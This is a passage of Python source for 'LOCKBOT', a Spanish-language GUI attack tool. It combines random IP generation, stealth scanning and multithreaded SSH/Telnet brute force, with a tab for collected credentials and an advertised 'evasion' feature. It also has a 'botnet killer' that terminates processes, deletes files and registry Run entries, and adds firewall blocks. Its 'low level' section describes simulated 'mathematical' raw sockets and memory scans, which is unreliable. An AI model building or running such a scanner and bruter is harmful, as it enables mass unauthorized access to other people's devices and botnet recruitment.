                    except:
                        pass
                        
                except (psutil.NoSuchProcess, psutil.AccessDenied):
                    continue
            
            return botnet_processes
            
        except Exception as e:
            self.log_callback(f"Error scanning processes: {str(e)}", "ERROR")
            return []
    
    def kill_process(self, pid):
        try:
            process = psutil.Process(pid)
            process.terminate()
            
            try:
                process.wait(timeout=3)
            except psutil.TimeoutExpired:
                process.kill()
            
            return True
        except Exception as e:
            return False
    
    def clean_registry_windows(self):
        import winreg
        
        malicious_keys = [
            r"Software\Microsoft\Windows\CurrentVersion\Run",
            r"Software\Microsoft\Windows\CurrentVersion\RunOnce",
            r"Software\Microsoft\Windows\CurrentVersion\RunServices",
            r"Software\Wow6432Node\Microsoft\Windows\CurrentVersion\Run"
        ]
        
        cleaned = []
        
        try:
            for key_path in malicious_keys:
                try:
                    key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, key_path, 
                                       0, winreg.KEY_READ | winreg.KEY_WRITE)
                    
                    i = 0
                    while True:
                        try:
                            name, value, _ = winreg.EnumValue(key, i)
                            
                            for botnet, signatures in self.botnet_signatures.items():
                                for signature in signatures:
                                    if signature.lower() in value.lower():
                                        try:
                                            winreg.DeleteValue(key, name)
                                            cleaned.append(f"HKCU\\{key_path}\\{name}")
                                            break
                                        except:
                                            pass
                            i += 1
                        except WindowsError:
                            break
                    
                    winreg.CloseKey(key)
                    
                except WindowsError:
                    continue
            
            return cleaned
            
        except Exception as e:
            self.log_callback(f"Error cleaning registry: {str(e)}", "ERROR")
            return []
    
    def remove_malicious_files(self):
        suspicious_locations = [
            os.path.expandvars("%TEMP%"),
            os.path.expandvars("%APPDATA%"),
            os.path.expandvars("%LOCALAPPDATA%"),
            os.path.expandvars("%PROGRAMDATA%"),
            os.path.join(os.environ['SYSTEMDRIVE'], 'Windows', 'Temp')
        ]
        
        removed_files = []
        
        for location in suspicious_locations:
            if os.path.exists(location):
                for root, dirs, files in os.walk(location):
                    for file in files:
                        file_path = os.path.join(root, file)
                        file_lower = file.lower()
                        
                        for botnet, signatures in self.botnet_signatures.items():
                            for signature in signatures:
                                if signature.lower() in file_lower:
                                    try:
                                        os.remove(file_path)
                                        removed_files.append(file_path)
                                        break
                                    except:
                                        pass
        
        return removed_files
    
    def scan_network_connections(self):
        suspicious_connections = []
        
        try:
            for conn in psutil.net_connections(kind='inet'):
                if conn.status == 'ESTABLISHED' and conn.raddr:
                    ip, port = conn.raddr
                    
                    if port in self.malicious_ports:
                        suspicious_connections.append({
                            'local': f"{conn.laddr.ip}:{conn.laddr.port}",
                            'remote': f"{ip}:{port}",
                            'status': conn.status,
                            'pid': conn.pid
                        })
                    
                    try:
                        import socket
                        hostname = socket.gethostbyaddr(ip)[0] if ip else ''
                        
                        for cnc in self.cnc_servers:
                            if cnc in hostname.lower():
                                suspicious_connections.append({
                                    'local': f"{conn.laddr.ip}:{conn.laddr.port}",
                                    'remote': f"{hostname}:{port}",
                                    'status': conn.status,
                                    'pid': conn.pid,
                                    'type': 'C&C Server'
                                })
                    except:
                        pass
        
        except Exception as e:
            self.log_callback(f"Error scanning connections: {str(e)}", "ERROR")
        
        return suspicious_connections
    
    def block_malicious_ips(self, ips):
        blocked = []
        
        try:
            import platform
            system = platform.system()
            
            for ip in ips[:10]:
                try:
                    if system == 'Windows':
                        os.system(f'netsh advfirewall firewall add rule name="BLOCK_BOTNET_{ip}" dir=out action=block remoteip={ip}')
                        os.system(f'netsh advfirewall firewall add rule name="BLOCK_BOTNET_{ip}" dir=in action=block remoteip={ip}')
                    elif system == 'Linux':
                        os.system(f'iptables -A OUTPUT -d {ip} -j DROP')
                        os.system(f'iptables -A INPUT -s {ip} -j DROP')
                    
                    blocked.append(ip)
                except:
                    pass
        
        except Exception as e:
            self.log_callback(f"Error blocking IPs: {str(e)}", "ERROR")
        
        return blocked
    
    def full_cleanup(self):
        self.log_callback("INICIANDO LIMPIEZA DE BOTNETS...", "BOTNET")
        
        results = {
            'processes_killed': 0,
            'files_removed': 0,
            'registry_cleaned': 0,
            'connections_blocked': 0,
            'ips_blocked': 0
        }
        
        try:
            botnet_processes = self.scan_processes()
            
            self.log_callback(f"Procesos botnet detectados: {len(botnet_processes)}", "BOTNET")
            
            for proc in botnet_processes:
                self.log_callback(f"Detectado: {proc['botnet']} - PID: {proc['pid']} - {proc['name']}", "WARN")
                
                if self.kill_process(proc['pid']):
                    results['processes_killed'] += 1
                    self.log_callback(f"Proceso {proc['pid']} eliminado", "SUCCESS")
                else:
                    self.log_callback(f"No se pudo eliminar proceso {proc['pid']}", "ERROR")
            
            if sys.platform == 'win32':
                cleaned_keys = self.clean_registry_windows()
                results['registry_cleaned'] = len(cleaned_keys)
                self.log_callback(f"Claves de registro limpiadas: {len(cleaned_keys)}", "BOTNET")
            
            removed_files = self.remove_malicious_files()
            results['files_removed'] = len(removed_files)
            self.log_callback(f"Archivos maliciosos eliminados: {len(removed_files)}", "BOTNET")
            
            suspicious_conns = self.scan_network_connections()
            results['connections_blocked'] = len(suspicious_conns)
            self.log_callback(f"Conexiones sospechosas: {len(suspicious_conns)}", "BOTNET")
            
            malicious_ips = list(set([conn['remote'].split(':')[0] for conn in suspicious_conns]))
            blocked_ips = self.block_malicious_ips(malicious_ips)
            results['ips_blocked'] = len(blocked_ips)
            self.log_callback(f"IPs bloqueadas: {len(blocked_ips)}", "BOTNET")
            
            self.log_callback(f"LIMPIEZA COMPLETADA: {results}", "SUCCESS")
            
            return results
            
        except Exception as e:
            self.log_callback(f"Error en limpieza: {str(e)}", "ERROR")
            return results

class Lockbot:
    def __init__(self, root):
        self.root = root
        self.root.title("LOCKBOT")
        self.root.geometry("1400x900")
        self.root.configure(bg='#0a0a0a')
        
        self.root.protocol("WM_DELETE_WINDOW", self.on_closing)
        
        self.scan_config = OptimizedScanConfig()
        self.brute_config = OptimizedBruteConfig()
        
        self.ip_generator = OptimizedIPGenerator()
        self.stealth_scanner = None
        self.stealth_bruter = None
        self.ultra_scanner = UltraScannerOptimized(self.log)
        self.botnet_killer = BotnetKiller(self.log)
        self.low_level = LowLevelEngine()
        
        self.scanning = False
        self.bruting = False
        self.ultra_running = False
        
        self.rotation_counter = 0
        self.cpu_usage = 0
        self.active_threads = 0
        
        self.results_cache = []
        self.creds_cache = []
        
        self.build_ui()
        
        self.update_stats()
        
        self.log("LOCKBOT INICIADO", "SUCCESS")
        self.log(f"Version: 5.0 | Bot Killer: ACTIVO | Low Level: {'SI' if self.low_level.raw_socket_enabled else 'NO'}", "INFO")
        self.log("Use con odio esto.", "WARN")
    
    def on_closing(self):
        if messagebox.askokcancel("Salir", "Esta seguro de que desea salir?"):
            self.stop_all_operations()
            self.root.destroy()
    
    def stop_all_operations(self):
        if self.scanning and self.stealth_scanner:
            self.stealth_scanner.stop()
        if self.bruting and self.stealth_bruter:
            self.stealth_bruter.stop()
        if self.ultra_running:
            self.ultra_scanner.stop()
    
    def build_ui(self):
        main_frame = tk.Frame(self.root, bg='#0a0a0a')
        main_frame.pack(fill=tk.BOTH, expand=True, padx=5, pady=5)
        
        control_frame = tk.Frame(main_frame, bg='#111111', width=380)
        control_frame.pack(side=tk.LEFT, fill=tk.Y, padx=(0, 5))
        control_frame.pack_propagate(False)
        
        title = tk.Label(control_frame, text="LOCKBOT", 
                        bg='#111111', fg='#00ffff', 
                        font=('Courier', 14, 'bold'), justify=tk.CENTER)
        title.pack(pady=(10, 15))
        
        cpu_frame = tk.LabelFrame(control_frame, text="MONITOR DE SISTEMA", 
                                 bg='#111111', fg='#00ff00',
                                 font=('Courier', 10, 'bold'))
        cpu_frame.pack(fill=tk.X, padx=10, pady=5)
        
        self.cpu_stats_label = tk.Label(cpu_frame, 
                                       text="CPU: 0%\nThreads: 0\nEstado: Inactivo",
                                       bg='#111111', fg='#00ffff',
                                       font=('Courier', 9), justify=tk.LEFT)
        self.cpu_stats_label.pack(pady=5)
        
        mode_frame = tk.LabelFrame(control_frame, text="MODO OPTIMIZADO", 
                                  bg='#111111', fg='#ffaa00',
                                  font=('Courier', 10, 'bold'))
        mode_frame.pack(fill=tk.X, padx=10, pady=5)
        
        self.optimized_var = tk.BooleanVar(value=True)
        tk.Checkbutton(mode_frame, text="CPU Throttling Automatico", 
                      variable=self.optimized_var,
                      bg='#111111', fg='#aaa', selectcolor='#222222',
                      font=('Courier', 8)).pack(pady=3)
        
        self.real_ssh_var = tk.BooleanVar(value=HAS_REAL_SSH)
        ssh_check = tk.Checkbutton(mode_frame, text="Usar SSH Real (paramiko)", 
                                  variable=self.real_ssh_var,
                                  bg='#111111', fg='#aaa', selectcolor='#222222',
                                  font=('Courier', 8))
        ssh_check.pack(pady=3)
        if not HAS_REAL_SSH:
            ssh_check.config(state=tk.DISABLED)
        
        self.low_level_var = tk.BooleanVar(value=self.low_level.raw_socket_enabled)
        low_level_check = tk.Checkbutton(mode_frame, text="Modo Low Level", 
                                        variable=self.low_level_var,
                                        bg='#111111', fg='#aaa', selectcolor='#222222',
                                        font=('Courier', 8))
        low_level_check.pack(pady=3)
        
        scan_frame = tk.LabelFrame(control_frame, text="ESCANEO OPTIMIZADO", 
                                  bg='#111111', fg='#00ff00', 
                                  font=('Courier', 10, 'bold'))
        scan_frame.pack(fill=tk.X, padx=10, pady=10)
        
        tk.Label(scan_frame, text="Hilos Max:", bg='#111111', fg='#aaa',
                font=('Courier', 8)).grid(row=0, column=0, sticky='w', padx=5, pady=2)
        self.scan_threads = tk.Spinbox(scan_frame, from_=1, to=100, width=12,
                                      bg='#222222', fg='white', font=('Courier', 8))
        self.scan_threads.delete(0, tk.END)
        self.scan_threads.insert(0, "40")
        self.scan_threads.grid(row=0, column=1, padx=5, pady=2)
        
        tk.Label(scan_frame, text="Delay (ms):", bg='#111111', fg='#aaa',
                font=('Courier', 8)).grid(row=1, column=0, sticky='w', padx=5, pady=2)
        self.scan_delay = tk.Spinbox(scan_frame, from_=10, to=2000, width=12,
                                    bg='#222222', fg='white', font=('Courier', 8))
        self.scan_delay.delete(0, tk.END)
        self.scan_delay.insert(0, "100")
        self.scan_delay.grid(row=1, column=1, padx=5, pady=2)
        
        btn_frame = tk.Frame(scan_frame, bg='#111111')
        btn_frame.grid(row=2, column=0, columnspan=2, pady=10)
        
        self.start_scan_btn = tk.Button(btn_frame, text="INICIAR SCAN", 
                                       command=self.start_optimized_scan,
                                       bg='#008800', fg='white',
                                       font=('Arial', 9, 'bold'), width=15)
        self.start_scan_btn.pack(side=tk.LEFT, padx=2)
        
        self.stop_scan_btn = tk.Button(btn_frame, text="DETENER", 
                                      command=self.stop_optimized_scan,
                                      bg='#880000', fg='white',
                                      font=('Arial', 9, 'bold'), width=10,
                                      state=tk.DISABLED)
        self.stop_scan_btn.pack(side=tk.LEFT, padx=2)
        
        brute_frame = tk.LabelFrame(control_frame, text="BRUTE FORCE OPTIMIZADO", 
                                   bg='#111111', fg='#ff5555',
                                   font=('Courier', 10, 'bold'))
        brute_frame.pack(fill=tk.X, padx=10, pady=10)
        
        tk.Label(brute_frame, text="Hilos Max:", bg='#111111', fg='#aaa',
                font=('Courier', 8)).grid(row=0, column=0, sticky='w', padx=5, pady=2)
        self.brute_threads = tk.Spinbox(brute_frame, from_=1, to=50, width=12,
                                       bg='#222222', fg='white', font=('Courier', 8))
        self.brute_threads.delete(0, tk.END)
        self.brute_threads.insert(0, "15")
        self.brute_threads.grid(row=0, column=1, padx=5, pady=2)
        
        tk.Label(brute_frame, text="Delay (ms):", bg='#111111', fg='#aaa',
                font=('Courier', 8)).grid(row=1, column=0, sticky='w', padx=5, pady=2)
        self.brute_delay = tk.Spinbox(brute_frame, from_=50, to=2000, width=12,
                                     bg='#222222', fg='white', font=('Courier', 8))
        self.brute_delay.delete(0, tk.END)
        self.brute_delay.insert(0, "200")
        self.brute_delay.grid(row=1, column=1, padx=5, pady=2)
        
        wl_frame = tk.Frame(brute_frame, bg='#111111')
        wl_frame.grid(row=2, column=0, columnspan=2, pady=5)
        
        self.load_users_btn = tk.Button(wl_frame, text="Usuarios", 
                                       command=self.load_user_list,
                                       bg='#333333', fg='white', width=10,
                                       font=('Arial', 8))
        self.load_users_btn.pack(side=tk.LEFT, padx=2)
        
        self.load_passwords_btn = tk.Button(wl_frame, text="Contraseñas", 
                                           command=self.load_password_list,
                                           bg='#333333', fg='white', width=10,
                                           font=('Arial', 8))
        self.load_passwords_btn.pack(side=tk.LEFT, padx=2)
        
        brute_btn_frame = tk.Frame(brute_frame, bg='#111111')
        brute_btn_frame.grid(row=3, column=0, columnspan=2, pady=10)
        
        self.start_brute_btn = tk.Button(brute_btn_frame, text="INICIAR BRUTE", 
                                        command=self.start_optimized_brute,
                                        bg='#aa0000', fg='white',
                                        font=('Arial', 9, 'bold'), width=15)
        self.start_brute_btn.pack(side=tk.LEFT, padx=2)
        
        self.stop_brute_btn = tk.Button(brute_btn_frame, text="DETENER", 
                                       command=self.stop_optimized_brute,
                                       bg='#880000', fg='white',
                                       font=('Arial', 9, 'bold'), width=10,
                                       state=tk.DISABLED)
        self.stop_brute_btn.pack(side=tk.LEFT, padx=2)
        
        ultra_frame = tk.LabelFrame(control_frame, text="SCANNER ULTRA", 
                                   bg='#111111', fg='#ff00ff',
                                   font=('Courier', 10, 'bold'))
        ultra_frame.pack(fill=tk.X, padx=10, pady=10)
        
        info_label = tk.Label(ultra_frame, 
                             text="CPU Throttling Automatico\n"
                                  "Escaneo ultra rapido\n"
                                  "Multi-threading optimizado\n"
                                  "Sin privilegios root",
                             bg='#111111', fg='#00ff00',
                             font=('Courier', 7))
        info_label.pack(pady=5)
        
        ultra_btn_frame = tk.Frame(ultra_frame, bg='#111111')
        ultra_btn_frame.pack(pady=10)
        
        self.start_ultra_btn = tk.Button(ultra_btn_frame, text="EJECUTAR", 
                                        command=self.start_optimized_ultra,
                                        bg='#9900ff', fg='white',
                                        font=('Arial', 9, 'bold'), width=12)
        self.start_ultra_btn.pack(side=tk.LEFT, padx=2)
        
        self.stop_ultra_btn = tk.Button(ultra_btn_frame, text="DETENER", 
                                       command=self.stop_optimized_ultra,
                                       bg='#880000', fg='white',
                                       font=('Arial', 9, 'bold'), width=10,
                                       state=tk.DISABLED)
        self.stop_ultra_btn.pack(side=tk.LEFT, padx=2)
        
        botnet_frame = tk.LabelFrame(control_frame, text="BOTNET KILLER", 
                                    bg='#111111', fg='#ff0000',
                                    font=('Courier', 10, 'bold'))
        botnet_frame.pack(fill=tk.X, padx=10, pady=10)
        
        botnet_info = tk.Label(botnet_frame, 
                              text="Elimina botnets como:\n"
                                   "Mirai, Qbot, Emotet\n"
                                   "TrickBot, Zeus, Gh0st",
                              bg='#111111', fg='#ff8888',
                              font=('Courier', 7))
        botnet_info.pack(pady=5)
        
        botnet_btn_frame = tk.Frame(botnet_frame, bg='#111111')
        botnet_btn_frame.pack(pady=10)
        
        self.scan_botnet_btn = tk.Button(botnet_btn_frame, text="ESCANEAR", 
                                        command=self.scan_botnet_processes,
                                        bg='#333333', fg='white',
                                        font=('Arial', 8, 'bold'), width=12)
        self.scan_botnet_btn.pack(side=tk.LEFT, padx=2)
        
        self.kill_botnet_btn = tk.Button(botnet_btn_frame, text="ELIMINAR", 
                                        command=self.kill_botnet_processes,
                                        bg='#ff0000', fg='white',
                                        font=('Arial', 8, 'bold'), width=12)
        self.kill_botnet_btn.pack(side=tk.LEFT, padx=2)
        
        self.full_clean_btn = tk.Button(botnet_btn_frame, text="LIMPIEZA TOTAL", 
                                       command=self.full_botnet_cleanup,
                                       bg='#aa0000', fg='white',
                                       font=('Arial', 8, 'bold'), width=15)
        self.full_clean_btn.pack(pady=5)
        
        low_level_frame = tk.LabelFrame(control_frame, text="LOW LEVEL", 
                                       bg='#111111', fg='#00ffff',
                                       font=('Courier', 10, 'bold'))
        low_level_frame.pack(fill=tk.X, padx=10, pady=10)
        
        ll_btn_frame = tk.Frame(low_level_frame, bg='#111111')
        ll_btn_frame.pack(pady=5)
        
        self.mem_scan_btn = tk.Button(ll_btn_frame, text="MEM SCAN", 
                                     command=self.scan_memory_patterns,
                                     bg='#333333', fg='white',
                                     font=('Arial', 8, 'bold'), width=10)
        self.mem_scan_btn.pack(side=tk.LEFT, padx=2)
        
        self.raw_test_btn = tk.Button(ll_btn_frame, text="RAW TEST", 
                                     command=self.test_raw_socket,
                                     bg='#333333', fg='white',
                                     font=('Arial', 8, 'bold'), width=10)
        self.raw_test_btn.pack(side=tk.LEFT, padx=2)
        
        stats_frame = tk.LabelFrame(control_frame, text="ESTADISTICAS DETALLADAS", 
                                   bg='#111111', fg='#ffff00',
                                   font=('Courier', 10, 'bold'))
        stats_frame.pack(fill=tk.X, padx=10, pady=10)
        
        self.stats_label = tk.Label(stats_frame, 
                                   text="IPs Escaneadas: 0\n"
                                        "Puertos Abiertos: 0\n"
                                        "SSH Encontrados: 0\n"
                                        "Telnet Encontrados: 0\n"
                                        "CPU: 0%\n"
                                        "Threads: 0\n"
                                        "Estado: Inactivo",
                                   bg='#111111', fg='#aaaaaa',
                                   font=('Courier', 8), justify=tk.LEFT)
        self.stats_label.pack(padx=5, pady=5)
        
        right_frame = tk.Frame(main_frame, bg='#0a0a0a')
        right_frame.pack(side=tk.RIGHT, fill=tk.BOTH, expand=True)
        
        self.notebook = ttk.Notebook(right_frame)
        self.notebook.pack(fill=tk.BOTH, expand=True)
        
        style = ttk.Style()
        style.theme_use('clam')
        style.configure('TNotebook', background='#111111', borderwidth=0)
        style.configure('TNotebook.Tab', background='#222222', foreground='white',
                       padding=[10, 2], font=('Courier', 9))
        style.map('TNotebook.Tab', background=[('selected', '#333333')])
        
        term_tab = tk.Frame(self.notebook, bg='#0a0a0a')
        self.notebook.add(term_tab, text="TERMINAL")
        
        self.terminal = scrolledtext.ScrolledText(term_tab, wrap=tk.WORD,
                                                 bg='#000000', fg='#00ff00',
                                                 insertbackground='#00ff00',
                                                 font=('Consolas', 9))
        self.terminal.pack(fill=tk.BOTH, expand=True, padx=2, pady=2)
        
        cmd_frame = tk.Frame(term_tab, bg='#0a0a0a')
        cmd_frame.pack(fill=tk.X, padx=2, pady=2)
        
        tk.Label(cmd_frame, text="[LOCKBOT]>", bg='#0a0a0a', fg='#00ff00',
                font=('Consolas', 10, 'bold')).pack(side=tk.LEFT, padx=5)
        
        self.cmd_entry = tk.Entry(cmd_frame, bg='#111111', fg='white',
                                 insertbackground='white', font=('Consolas', 9))
        self.cmd_entry.pack(side=tk.LEFT, fill=tk.X, expand=True, padx=5)
        self.cmd_entry.bind('<Return>', lambda e: self.send_command())
        
        self.send_btn = tk.Button(cmd_frame, text="ENVIAR", command=self.send_command,
                                 bg='#008800', fg='white', width=8)
        self.send_btn.pack(side=tk.LEFT, padx=5)
        
        results_tab = tk.Frame(self.notebook, bg='#0a0a0a')
        self.notebook.add(results_tab, text="RESULTADOS")
        
        results_container = tk.Frame(results_tab, bg='#0a0a0a')
        results_container.pack(fill=tk.BOTH, expand=True, padx=2, pady=2)
        
        scrollbar = tk.Scrollbar(results_container)
        scrollbar.pack(side=tk.RIGHT, fill=tk.Y)
        
        self.results_list = tk.Listbox(results_container, bg='#111111', fg='#00ffff',
                                      font=('Consolas', 9), selectbackground='#333333',
                                      yscrollcommand=scrollbar.set)
        self.results_list.pack(fill=tk.BOTH, expand=True)
        
        scrollbar.config(command=self.results_list.yview)
        
        creds_tab = tk.Frame(self.notebook, bg='#0a0a0a')
        self.notebook.add(creds_tab, text="CREDENCIALES")
        
        creds_container = tk.Frame(creds_tab, bg='#0a0a0a')
        creds_container.pack(fill=tk.BOTH, expand=True, padx=2, pady=2)
        
        creds_scrollbar = tk.Scrollbar(creds_container)
        creds_scrollbar.pack(side=tk.RIGHT, fill=tk.Y)
        
        self.creds_list = tk.Listbox(creds_container, bg='#111111', fg='#ff00ff',
                                    font=('Consolas', 9), selectbackground='#333333',
                                    yscrollcommand=creds_scrollbar.set)
        self.creds_list.pack(fill=tk.BOTH, expand=True)
        
        creds_scrollbar.config(command=self.creds_list.yview)
        
        logs_tab = tk.Frame(self.notebook, bg='#0a0a0a')
        self.notebook.add(logs_tab, text="LOGS")
        
        self.logs_text = scrolledtext.ScrolledText(logs_tab, wrap=tk.WORD,
                                                  bg='#111111', fg='#aaaaaa',
                                                  font=('Consolas', 8))
        self.logs_text.pack(fill=tk.BOTH, expand=True, padx=2, pady=2)
        
        sys_tab = tk.Frame(self.notebook, bg='#0a0a0a')
        self.notebook.add(sys_tab, text="SISTEMA")
        
        sys_info = scrolledtext.ScrolledText(sys_tab, wrap=tk.WORD,
                                            bg='#111111', fg='#ffff00',
                                            font=('Consolas', 8))
        sys_info.pack(fill=tk.BOTH, expand=True, padx=2, pady=2)
        
        try:
            cpu_count = psutil.cpu_count()
            memory = psutil.virtual_memory()
            sys_info.insert(tk.END, f"SISTEMA DETECTADO:\n")
            sys_info.insert(tk.END, f"Procesadores: {cpu_count}\n")
            sys_info.insert(tk.END, f"Memoria Total: {memory.total // (1024**3)} GB\n")
            sys_info.insert(tk.END, f"Memoria Disponible: {memory.available // (1024**3)} GB\n")
            sys_info.insert(tk.END, f"SSH Real: {'DISPONIBLE' if HAS_REAL_SSH else 'NO DISPONIBLE'}\n")
            sys_info.insert(tk.END, f"Low Level: {'DISPONIBLE' if self.low_level.raw_socket_enabled else 'NO DISPONIBLE'}\n")
            sys_info.insert(tk.END, "\nCONFIGURACION RECOMENDADA:\n")
            sys_info.insert(tk.END, f"Hilos Escaneo: {min(50, cpu_count * 10)}\n")
            sys_info.insert(tk.END, f"Hilos Brute: {min(20, cpu_count * 5)}\n")
        except:
            sys_info.insert(tk.END, "Informacion del sistema no disponible\n")
        
        sys_info.insert(tk.END, "\n" + "="*60 + "\n\n")
        sys_info.insert(tk.END, "CARACTERISTICAS OPTIMIZADAS:\n")
        sys_info.insert(tk.END, "CPU Throttling Automatico\n")
        sys_info.insert(tk.END, "SSH/Telnet Real con Paramiko\n")
        sys_info.insert(tk.END, "Bot Killer para botnets famosas\n")
        sys_info.insert(tk.END, "Generacion de IPs Optimizada\n")
        sys_info.insert(tk.END, "Control de Threads Inteligente\n")
        sys_info.insert(tk.END, "Evasion Mejorada\n")
        sys_info.insert(tk.END, "Low Level Operations\n")
        sys_info.config(state=tk.DISABLED)
        
        ultra_tab = tk.Frame(self.notebook, bg='#0a0a0a')
        self.notebook.add(ultra_tab, text="ULTRA INFO")
        
        ultra_info = scrolledtext.ScrolledText(ultra_tab, wrap=tk.WORD,
                                              bg='#111111', fg='#ff00ff',
                                              font=('Consolas', 8))
        ultra_info.pack(fill=tk.BOTH, expand=True, padx=2, pady=2)
        
        ultra_info.insert(tk.END, self.ultra_scanner.show_info())
        ultra_info.config(state=tk.DISABLED)
        
        botnet_tab = tk.Frame(self.notebook, bg='#0a0a0a')
        self.notebook.add(botnet_tab, text="BOTNET KILLER")
        
        botnet_info_text = scrolledtext.ScrolledText(botnet_tab, wrap=tk.WORD,
                                                    bg='#111111', fg='#ff8888',
                                                    font=('Consolas', 8))
        botnet_info_text.pack(fill=tk.BOTH, expand=True, padx=2, pady=2)
        
        botnet_info = """
                    BOTNET KILLER 
                     moderfacker

  DETECTA Y ELIMINA BOTNETS:

  Mirai           - Botnet IoT masiva
  Qbot/Qakbot     - Troyano bancario
  Emotet          - Malware polimorfico
  TrickBot        - Troyano bancario avanzado
  Zeus            - Kit de troyanos bancarios
  Gh0st RAT       - Herramienta de acceso remoto
  DarkComet       - RAT para Windows
  Andromeda       - Botnet modular
  Necurs          - Botnet de spam
  Pushdo         - Botnet de spam/DDoS

  FUNCIONALIDADES:

  Escaneo de procesos maliciosos
  Eliminacion de procesos botnet
  Limpieza de registro (Windows)
  Eliminacion de archivos maliciosos
  Deteccion de conexiones C&C
  Bloqueo de IPs maliciosas
  Limpieza completa del sistema

  ADVERTENCIA:
  Solo usar en sistemas propios o con autorizacion.
  Puede detectar falsos positivos.
        """
        
        botnet_info_text.insert(tk.END, botnet_info)
        botnet_info_text.config(state=tk.DISABLED)
        
        low_level_tab = tk.Frame(self.notebook, bg='#0a0a0a')
        self.notebook.add(low_level_tab, text="LOW LEVEL")
        
        ll_info = scrolledtext.ScrolledText(low_level_tab, wrap=tk.WORD,
                                           bg='#111111', fg='#00ffff',
                                           font=('Consolas', 8))
        ll_info.pack(fill=tk.BOTH, expand=True, padx=2, pady=2)
        
        ll_info_text = """
                    LOW LEVEL ENGINE
                   (Matematica Simulation)

  RAW SOCKETS MATEMATICOS:
  - Construccion de headers IP matematicamente
  - Calculo de checksums optimizado
  - Generacion de paquetes sin privilegios root
  - Simulacion de envio raw con sockets normales

  MEMORY PATTERN SCANNING:
  - Busqueda de patrones mediante hashing matematico
  - Optimizacion de offsets con primos grandes
  - Verificacion de memoria sin acceso directo
  - Deteccion de patrones maliciosos

  OPERACIONES MATEMATICAS:
  - Algebra booleana para verificacion
  - Hashing optimizado para grandes datasets
  - Calculo de posiciones de memoria simuladas
  - Generacion de patrones unicos por proceso

  ESTADO: """ + ("ACTIVO (ROOT)" if self.low_level.raw_socket_enabled else "SIMULADO (NO ROOT)") + """
  
  Nota: Sin privilegios root/admin, se usa simulacion matematica.
        """
        
        ll_info.insert(tk.END, ll_info_text)
        ll_info.config(state=tk.DISABLED)
    
    def log(self, message: str, level: str = "INFO"):
        try:
            colors = {
                "INFO": "#00ff00",
                "WARN": "#ffff00",
                "ERROR": "#ff0000",
                "SUCCESS": "#00ffff",
                "STEALTH": "#ff8800",
                "ULTRA": "#ff00ff",
                "SYSTEM": "#ff55ff",
                "BOTNET": "#ff8888",
                "LOWLEVEL": "#00ffff"
            }
            color = colors.get(level, "#00ff00")
            
            tag = f"log_{level}"
            self.terminal.tag_config(tag, foreground=color)
            
            self.rotation_counter += 1
            
            timestamp = time.strftime('%H:%M:%S')
            formatted_msg = f"[{timestamp}] [{level}] {message}"
            
            self.terminal.insert(tk.END, formatted_msg + "\n", tag)
            self.terminal.see(tk.END)
            
            self.logs_text.insert(tk.END, formatted_msg + "\n")
            self.logs_text.see(tk.END)
            
            if self.logs_text.get(1.0, tk.END).count('\n') > 1000:
                self.logs_text.delete(1.0, "100.0")
            
        except Exception as e:
            print(f"[{level}] {message}")
    
    def scan_botnet_processes(self):
        try:
            self.log("ESCANEANDO PROCESOS BOTNET...", "BOTNET")
            botnet_processes = self.botnet_killer.scan_processes()
            
            if botnet_processes:
                self.log(f"DETECTADOS {len(botnet_processes)} PROCESOS SOSPECHOSOS:", "WARN")
                for proc in botnet_processes:
                    self.log(f"{proc['botnet']} - PID: {proc['pid']} - {proc['name']}", "BOTNET")
                    if 'signature' in proc:
                        self.log(f"Signatura: {proc['signature']}", "BOTNET")
            else:
                self.log("NO SE DETECTARON PROCESOS BOTNET", "SUCCESS")
                
            return botnet_processes
            
        except Exception as e:
            self.log(f"Error escaneando botnets: {str(e)}", "ERROR")
            return []
    
    def kill_botnet_processes(self):
        try:
            botnet_processes = self.scan_botnet_processes()
            
            if not botnet_processes:
                return
            
            response = messagebox.askyesno("Confirmar", 
                                          f"Eliminar {len(botnet_processes)} procesos botnet?")
            
            if response:
                killed = 0
                for proc in botnet_processes:
                    if self.botnet_killer.kill_process(proc['pid']):
                        killed += 1
                        self.log(f"Proceso {proc['pid']} ({proc['botnet']}) eliminado", "SUCCESS")
                    else:
                        self.log(f"Error eliminando proceso {proc['pid']}", "ERROR")
                
                self.log(f"TOTAL ELIMINADOS: {killed}/{len(botnet_processes)}", "BOTNET")
            
        except Exception as e:
            self.log(f"Error eliminando botnets: {str(e)}", "ERROR")
    
    def full_botnet_cleanup(self):
        try:
            response = messagebox.askyesno("Confirmar", 
                                          "Ejecutar limpieza completa de botnets?\n\n"
                                          "Esto eliminara:\n"
                                          "Procesos maliciosos\n"
                                          "Archivos sospechosos\n"
                                          "Entradas de registro\n"
                                          "Conexiones maliciosas")
            
            if response:
                self.log("INICIANDO LIMPIEZA COMPLETA DE BOTNETS...", "BOTNET")
                
                cleanup_thread = threading.Thread(target=self._run_botnet_cleanup, daemon=True)
                cleanup_thread.start()
                
        except Exception as e:
            self.log(f"Error iniciando limpieza: {str(e)}", "ERROR")
    
    def _run_botnet_cleanup(self):
        try:
            results = self.botnet_killer.full_cleanup()
            
            self.log(f"RESULTADOS DE LIMPIEZA:", "BOTNET")
            self.log(f"Procesos eliminados: {results['processes_killed']}", "BOTNET")
            self.log(f"Archivos removidos: {results['files_removed']}", "BOTNET")
            self.log(f"Claves de registro: {results['registry_cleaned']}", "BOTNET")
            self.log(f"Conexiones bloqueadas: {results['connections_blocked']}", "BOTNET")
            self.log(f"IPs bloqueadas: {results['ips_blocked']}", "BOTNET")
            
            messagebox.showinfo("Limpieza Completada", 
                               f"Limpieza de botnets completada:\n\n"
                               f"Procesos eliminados: {results['processes_killed']}\n"
                               f"Archivos removidos: {results['files_removed']}\n"
                               f"Claves de registro: {results['registry_cleaned']}\n"
                               f"Conexiones bloqueadas: {results['connections_blocked']}\n"
                               f"IPs bloqueadas: {results['ips_blocked']}")
            
        except Exception as e:
            self.log(f"Error en limpieza: {str(e)}", "ERROR")
    
    def scan_memory_patterns(self):
        try:
            self.log("ESCANEANDO PATRONES DE MEMORIA...", "LOWLEVEL")
            
            common_processes = ['chrome', 'firefox', 'explorer', 'svchost', 'python']
            optimized_patterns = self.low_level.optimize_memory_access(common_processes)
            
            for process, pattern in optimized_patterns:
                results = self.low_level.memory_pattern_scan(pattern, process)
                if results:
                    for pid, offset in results[:5]:
                        self.log(f"Patron encontrado en {process} (PID: {pid}) en offset: 0x{offset:08X}", "LOWLEVEL")
                else:
                    self.log(f"No se encontraron patrones en {process}", "LOWLEVEL")
            
            self.log("ESCANEO DE MEMORIA COMPLETADO", "LOWLEVEL")
            
        except Exception as e:
